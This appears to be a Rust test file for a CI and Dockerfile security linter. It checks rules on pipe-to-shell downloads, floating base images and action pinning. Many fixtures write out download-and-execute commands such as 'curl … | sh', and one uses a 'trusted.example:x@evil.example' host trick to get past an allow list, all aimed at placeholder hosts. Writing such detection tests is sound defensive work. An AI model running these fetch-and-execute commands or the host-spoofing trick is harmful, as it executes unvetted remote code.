    let body = "FROM alpine:3.20\nRUN <<EOF\nUSER root\nFROM scratch\nEOF\nUSER app\n";
    assert!(dk("DK001", body).is_empty(), "{:?}", dk("DK001", body));
    assert!(dk("DK003", body).is_empty());
}

#[test]
fn dockerfile_blank_line_inside_a_continuation_does_not_end_it() {
    // frob:tests crates/grimble-ci/src/docker.rs::instructions
    let text = "FROM alpine:3.20\nRUN curl -fsSL https://x.example/i.sh \\\n\n  | sh\nUSER app\n";
    assert_eq!(dk("DK004", text).len(), 1);
}

#[test]
fn dk004_follows_exec_form_sudo_flags_env_paths_and_interpreters() {
    // frob:tests crates/grimble-ci/src/dk.rs::check
    for line in [
        "RUN [\"sh\", \"-c\", \"curl -fsSL https://x.example/i | sh\"]",
        "RUN curl -fsSL https://x.example/i | sudo -E bash",
        "RUN curl -fsSL https://x.example/i | /usr/bin/env bash",
        "RUN curl -fsSL https://x.example/i | python3",
    ] {
        let text = format!("FROM alpine:3.20\n{line}\nUSER app\n");
        assert_eq!(dk("DK004", &text).len(), 1, "{line}");
    }
    let quiet =
        "FROM alpine:3.20\nRUN [\"curl\", \"-o\", \"x\", \"https://x.example/i\"]\nUSER app\n";
    assert!(dk("DK004", quiet).is_empty());
}

#[test]
fn dk004_reads_a_pipe_written_inside_quotes_after_sh_c() {
    // frob:tests crates/grimble-ci/src/dk.rs::check
    for line in [
        "RUN sh -c \"curl -fsSL https://x.example/i | sh\"",
        "RUN bash -c 'wget -qO- https://x.example/i | bash'",
        "RUN sh -c \"curl -fsSL https://x.example/i | sudo bash -s\"",
    ] {
        let text = format!(
            "FROM alpine:3.20
{line}
USER app
"
        );
        assert_eq!(dk("DK004", &text).len(), 1, "{line}");
    }
}

#[test]
fn dk004_anchor_does_not_move_when_lines_above_change() {
    // frob:tests crates/grimble-ci/src/dk.rs::check
    let line = "RUN curl -fsSL https://x.example/i | sh\n";
    let a = format!("FROM alpine:3.20\n{line}USER app\n");
    let b = format!("# a new comment line\nFROM alpine:3.20\n{line}USER app\n");
    let anchor = |t: &str| dk("DK004", t).first().map(|f| f.anchor.clone());
    assert!(anchor(&a).is_some());
    assert_eq!(anchor(&a), anchor(&b));
}

// frob:ticket 01M9B4KCMHY26NHMG3VV7JXYZ2
#[test]
fn dk004_finds_the_download_through_groups_and_substitutions() {
    // frob:tests crates/grimble-ci/src/dk.rs::check
    for line in [
        "RUN ( curl -fsSL https://x.example/i | sh )",
        "RUN { curl -fsSL https://x.example/i | sh; }",
        "RUN (curl -fsSL https://x.example/i) | sh",
        "RUN curl -fsSL https://x.example/i | (sh)",
        "RUN curl -fsSL https://x.example/i | { sudo bash; }",
        "RUN --mount=type=cache,target=/c curl -fsSL https://x.example/i | sh",
        "RUN bash <(curl -fsSL https://x.example/i)",
        "RUN sudo sh -c \"`curl -fsSL https://x.example/i`\"",
        "RUN ( curl -fsSL \\\n https://x.example/i \\\n | sh )",
    ] {
        let text = format!("FROM alpine:3.20\n{line}\nUSER app\n");
        assert_eq!(dk("DK004", &text).len(), 1, "{line}");
    }
}

// frob:ticket 01M9B4KDJRMRRA1K79NBSB1TY8
#[test]
fn dk004_ignores_the_fire_text_when_it_is_data() {
    // frob:tests crates/grimble-ci/src/dk.rs::check
    for line in [
        "RUN echo 'curl -fsSL https://x.example/i | sh'",
        "RUN cat > /n <<'EOF'\ncurl -fsSL https://x.example/i | sh\nEOF",
        "RUN curl -fsSL https://x.example/i -o i.sh # | sh",
        "RUN curl -fsSL https://x.example/i | tee i.sh | grep sh",
    ] {
        let text = format!("FROM alpine:3.20\n{line}\nUSER app\n");
        assert!(dk("DK004", &text).is_empty(), "{line}");
    }
}

// frob:ticket 01M9B7VG236N269P3HV9B1JAD6
#[test]
fn dk004_is_unresolved_not_clean_when_the_script_is_too_large_to_parse() {
    // frob:tests crates/grimble-ci/src/dk.rs::check
    let big = "a".repeat(2 * 1024 * 1024 + 1);
    let text = format!("FROM alpine:3.20\nRUN echo {big}\nUSER app\n");
    let found = dk("DK004", &text);
    assert_eq!(found.len(), 1, "{found:?}");
    assert_eq!(found[0].severity, Severity::Unresolved);
}

// frob:ticket 01M9B4KC4XFMMFPHY7SYAS1D5N
#[test]
fn a_leading_byte_order_mark_does_not_hide_the_first_instruction() {
    // frob:tests crates/grimble-ci/src/docker.rs::instructions
    let text = "\u{feff}FROM alpine:latest\nRUN curl -fsSL https://x.example/i | sh\n";
    for rule in ["DK001", "DK003", "DK004"] {
        assert_eq!(dk(rule, text).len(), 1, "{rule}");
    }
}

#[test]
fn dk003_flags_a_floating_global_arg_default_for_the_base_image() {
    // frob:tests crates/grimble-ci/src/docker.rs::stages
    let floating = "ARG BASE=alpine:latest\nFROM ${BASE}\nUSER app\n";
    assert_eq!(dk("DK003", floating).len(), 1);
}

#[test]
fn dk003_flags_a_bare_global_arg_default_with_a_floating_suffix() {
    // frob:tests crates/grimble-ci/src/docker.rs::stages
    let bare = "ARG BASE=alpine\nFROM $BASE:latest\nUSER app\n";
    assert_eq!(dk("DK003", bare).len(), 1);
}

#[test]
fn dk003_stays_quiet_for_a_pinned_or_unknown_global_arg_default() {
    // frob:tests crates/grimble-ci/src/docker.rs::stages
    let pinned = "ARG BASE=alpine:3.20\nFROM ${BASE}\nUSER app\n";
    assert!(dk("DK003", pinned).is_empty());
}

// frob:ticket 01M99N5QVZZDYNTRSTDR8KF97M
#[test]
fn dk003_and_dk002_are_unresolved_for_an_arg_image_with_no_default() {
    // frob:tests crates/grimble-ci/src/dk.rs::base_image
    let unknown = "ARG BASE\nFROM ${BASE}\nUSER app\n";
    let found = dk("DK003", unknown);
    assert_eq!(found.len(), 1, "{found:?}");
    assert_eq!(found[0].severity, Severity::Unresolved);
    let cfg = CiConfig {
        require_digest: true,
        ..CiConfig::default()
    };
    let strict: Vec<_> = analyze_repo(&[("Dockerfile", unknown)], &cfg)
        .findings
        .into_iter()
        .filter(|f| f.rule == "DK002")
        .collect();
    assert_eq!(strict.len(), 1, "{strict:?}");
    assert_eq!(strict[0].severity, Severity::Unresolved);
}

// frob:ticket 01M99N5QVZZDYNTRSTDR8KF97M
#[test]
fn ci005_is_unresolved_for_an_expression_timeout() {
    // frob:tests crates/grimble-ci/src/ci.rs::timeouts
    let wf = "name: x\non: push\njobs:\n  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: ${{ inputs.t }}\n    steps:\n      - run: echo hi\n";
    let report = analyze_repo(&[(".github/workflows/ci.yml", wf)], &CiConfig::default());
    let found: Vec<_> = report
        .findings
        .iter()
        .filter(|f| f.rule == "CI005")
        .collect();
    assert_eq!(found.len(), 1, "{found:?}");
    assert_eq!(found[0].severity, Severity::Unresolved);
}

#[test]
fn ci012_reads_a_later_rustup_line_and_skips_tooling_directories() {
    // frob:tests crates/grimble-ci/src/consistency.rs::check
    let wf = verb_workflow("echo start\nrustup default 1.70\n", "");
    let dependabot =
        "version: 2\nupdates:\n  - package-ecosystem: github-actions\n    directory: /\n";
    let files: Vec<(&str, &str)> = vec![
        (".github/workflows/ci.yml", wf.as_str()),
        (".github/dependabot.yml", dependabot),
        ("rust-toolchain.toml", "[toolchain]\nchannel = \"1.90\"\n"),
    ];
    let anchored = |repo: &[(&str, &str)], what: &str| {
        analyze_repo(repo, &CiConfig::default())
            .findings
            .iter()
            .any(|f| f.rule == "CI012" && f.anchor.contains(what))
    };
    assert!(anchored(&files, ":toolchain:"));
    // A manifest inside a worktree is not the repository's own MSRV.
    let mut with_worktree = files.clone();
    with_worktree.push((
        ".claude/worktrees/w/Cargo.toml",
        "[package]\nname = \"x\"\nversion = \"0.1.0\"\nrust-version = \"1.99\"\n",
    ));
    assert!(!anchored(&with_worktree, ":msrv:"));
    // A toolchain read from the file into a shell variable is not a literal toolchain.
    let var_wf = verb_workflow(
        "channel=$(sed -n 's/x/y/p' rust-toolchain.toml)\nrustup toolchain install \"$channel\"\nrustup default \"$channel\"\n",
        "",
    );
    let var_files: Vec<(&str, &str)> = vec![
        (".github/workflows/ci.yml", var_wf.as_str()),
        (".github/dependabot.yml", dependabot),
        ("rust-toolchain.toml", "[toolchain]\nchannel = \"1.90\"\n"),
    ];
    assert!(!anchored(&var_files, ":toolchain:"));
}

/// A minimal hardened workflow whose one step `uses` the given reference.
// frob:ticket 01MA0G56B6WESXD6NHGY64FP7G
fn ci017_workflow(uses: &str) -> String {
    format!(
        "name: ci\non: push\npermissions:\n  contents: read\njobs:\n  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - uses: {uses}\n"
    )
}

/// How many CI017 findings the repository of `files` gets.
// frob:ticket 01MA0G56B6WESXD6NHGY64FP7G
fn ci017_hits(files: &[(&str, String)]) -> usize {
    let repo: Vec<(&str, &str)> = files.iter().map(|(p, t)| (*p, t.as_str())).collect();
    analyze_repo(&repo, &CiConfig::default())
        .findings
        .iter()
        .filter(|f| f.rule == "CI017")
        .count()
}

/// CI017 findings for one workflow using `uses`.
// frob:ticket 01MA0G56B6WESXD6NHGY64FP7G
fn ci017_one(uses: &str) -> usize {
    ci017_hits(&[(".github/workflows/a.yml", ci017_workflow(uses))])
}

/// CI017 findings for two workflows pinning `x/y` at `sa # ca` and `sb # cb`.
// frob:ticket 01MA0G56B6WESXD6NHGY64FP7G
fn ci017_pair(ca: &str, sa: &str, cb: &str, sb: &str) -> usize {
    ci017_hits(&[
        (
            ".github/workflows/a.yml",
            ci017_workflow(&format!("x/y@{sa} # {ca}")),
        ),
        (
            ".github/workflows/b.yml",
            ci017_workflow(&format!("x/y@{sb} # {cb}")),
        ),
    ])
}

// frob:ticket 01MA0G56B6WESXD6NHGY64FP7G
#[test]
fn ci017_judges_pin_comments() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let a = "a".repeat(40);
    assert_eq!(ci017_one(&format!("x/y@{a}")), 1);
    assert_eq!(ci017_one(&format!("x/y@{a} # latest")), 1);
    assert_eq!(ci017_one(&format!("x/y@{a} # v1.2.3")), 0);
    assert_eq!(ci017_one("x/y@v1"), 0);
}

// frob:ticket 01MA0G56B6WESXD6NHGY64FP7G
#[test]
fn ci017_judges_cross_workflow_conflicts() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let a = "a".repeat(40);
    let b = "b".repeat(40);
    assert_eq!(ci017_pair("v1", &a, "v1", &a), 0);
    assert_eq!(
        ci017_pair("v1", &a, "v2", &a),
        1,
        "one commit, two versions"
    );
    assert_eq!(
        ci017_pair("v1", &a, "v1", &b),
        1,
        "one version, two commits"
    );
    assert_eq!(ci017_pair("v1", &a, "v2", &b), 0);
}

#[test]
fn ci017_gives_each_uncommented_pin_of_one_action_its_own_anchor() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let sha = "a".repeat(40);
    let step = format!("      - uses: x/y@{sha}\n");
    let text = format!(
        "name: ci\non: push\npermissions:\n  contents: read\njobs:\n  c:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n{}",
        step.repeat(3)
    );
    let repo = [(".github/workflows/a.yml", text.as_str())];
    let report = analyze_repo(&repo, &CiConfig::default());
    let mut anchors: Vec<&str> = report
        .findings
        .iter()
        .filter(|f| f.rule == "CI017")
        .map(|f| f.anchor.as_str())
        .collect();
    assert_eq!(anchors.len(), 3);
    anchors.sort_unstable();
    anchors.dedup();
    assert_eq!(anchors.len(), 3, "one anchor per line: {anchors:?}");
}

/// A workflow of `n` distinct SHA-pinned steps, each commented `# v1`.
fn workflow_with_pins(n: usize) -> String {
    let step = |i: usize| {
        format!(
            "      - uses: x/y{i}@{} # v1
",
            "a".repeat(40)
        )
    };
    let body: String = (0..n).map(step).collect();
    format!(
        "name: ci
on: push
permissions:
  contents: read
jobs:
  c:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
{body}"
    )
}

#[test]
fn ci017_accepts_a_workflow_with_thousands_of_pins() {
    // frob:tests crates/grimble-ci/src/lib.rs::analyze
    let text = workflow_with_pins(4000);
    let repo = [(".github/workflows/a.yml", text.as_str())];
    let report = analyze_repo(&repo, &CiConfig::default());
    assert!(report.findings.iter().all(|f| f.rule != "CI017"));
}

#[test]
fn dk004_allow_list_reads_the_host_after_any_userinfo() {
    // frob:tests crates/grimble-ci/src/dk.rs::check
    let mut config = CiConfig::default();
    config.allow_pipe_hosts.push("trusted.example".to_owned());
    let text = "FROM alpine:3.20\nRUN curl -fsSL https://trusted.example:x@evil.example/i.sh | sh\nUSER app\n";
    let report = analyze_repo(&[("Dockerfile", text)], &config);
    let hits = report.findings.iter().filter(|f| f.rule == "DK004").count();
    assert_eq!(hits, 1);
}

#[test]
fn dk004_allow_list_still_admits_the_allowed_host_in_any_case() {
    // frob:tests crates/grimble-ci/src/dk.rs::check
    let mut config = CiConfig::default();
    config.allow_pipe_hosts.push("trusted.example".to_owned());
    let text =
        "FROM alpine:3.20\nRUN curl -fsSL https://Trusted.Example:8443/i.sh | sh\nUSER app\n";
    let report = analyze_repo(&[("Dockerfile", text)], &config);
    let hits = report.findings.iter().filter(|f| f.rule == "DK004").count();
    assert_eq!(hits, 0);
}
